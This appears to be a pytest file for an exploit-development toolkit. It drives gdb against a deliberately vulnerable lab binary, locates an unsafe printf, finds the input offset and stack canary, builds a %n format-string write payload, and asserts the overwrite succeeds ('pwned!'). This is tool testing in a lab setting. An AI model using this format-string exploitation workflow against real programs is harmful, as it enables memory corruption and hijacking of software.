"""Format string kit: find the bug, the offset of your input, the canary in the leak table, and a
%n write payload that really works."""

import time

from .gdb_pty import is_slice
from .test_bridge_exploit import script


def at_bug(bridge):
    b = bridge("fmt")
    c = b.client()
    b.gdb.cmd("starti", timeout=60)
    sites = c.call("fmt.sites")["sites"]
    bug = [s for s in sites if s["suspicious"]]
    assert [s["format"] for s in sites].count("const") == 2 and len(bug) == 1 and bug[0]["format"] == "stack"
    target = int(b.gdb.cmd("p/x (long)&target").split("=")[1].split()[0], 16)
    b.gdb.cmd(f"break *{bug[0]['addr']}")
    b.gdb.cmd("kill")
    b.gdb.send("pio run -b")
    time.sleep(2)
    return b, c, target


def test_offset_canary_and_a_working_write(bridge):
    b, c, target = at_bug(bridge)
    n = len(c.notes)
    script(c, 'sendlineafter(b"say: ", b"AAAAAAAA")\n')
    c.wait_note(is_slice("vmmap"), since=n, timeout=15)
    r = c.call("fmt.at", count=40)
    assert r["fn"] == "printf" and r["format"]["text"] == "AAAAAAAA\n" and r["dangerous"]
    off = r["input_at"]
    assert off == 8
    canary = [s for s in r["slots"] if s["kind"] == "canary"]
    assert canary and canary[0]["value"] == r["canary"]
    p = c.call("fmt.payload", offset=off, writes={hex(target): "0x1337"})
    assert p["length"] < 127 and not p["newlines"]
    # Second round: send it (continue first: the program is at the first printf's breakpoint).
    b.gdb.cmd("delete")
    b.gdb.send("continue &")
    time.sleep(0.5)
    done, _ = script(c, f'sendlineafter(b"say: ", bytes.fromhex("{p["hex"]}"))\nout = recvuntil(b"done")\n')
    assert done["ok"]
    assert "pwned!" in b.gdb.cmd("pi print(out)")
